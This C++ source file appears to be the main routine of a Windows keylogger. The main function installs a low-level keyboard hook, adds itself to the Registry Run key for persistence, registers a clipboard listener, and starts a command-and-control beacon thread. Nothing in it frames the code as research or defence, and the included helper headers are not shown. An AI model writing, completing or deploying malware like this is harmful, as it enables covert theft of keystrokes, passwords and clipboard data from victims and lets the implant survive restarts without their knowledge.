#include <windows.h>
#include <iostream>
#include <thread>
#include <keylogger.h>
#include <persistence.h>
#include <comms.h>

#pragma comment(lib, "User32.lib")

int main(int argc, char* argv[]) {
    Keylogger kl(L"VandeVen");
    wchar_t exePath[MAX_PATH];

    if (!getPath(exePath, MAX_PATH)) {
        std::cerr << "Unable to get exe path." << std::endl;
    }

    if (!WriteRegistryRun(exePath)) {
        std::cerr << "Persistence via Registry Run Key failed." << std::endl;
    }

    HHOOK hKeyboardHook = SetWindowsHookEx(
        WH_KEYBOARD_LL,
        kl.KBHook,
        GetModuleHandle(NULL),
        0
    );

    if (hKeyboardHook == NULL) {
        std::cerr << "Kb Hook Installation Failed: " << GetLastError() << std::endl;
        return 1;
    }

    HWND hwnd = kl.CreateCbWindow();
    AddClipboardFormatListener(hwnd);
    
    std::thread getMsg(&Keylogger::GetMessageLoop);
    std::thread C2Beacon(beaconLoop);

    getMsg.join();
    C2Beacon.join();

    UnhookWindowsHookEx(hKeyboardHook);
    RemoveClipboardFormatListener(hwnd);

    return 0;
}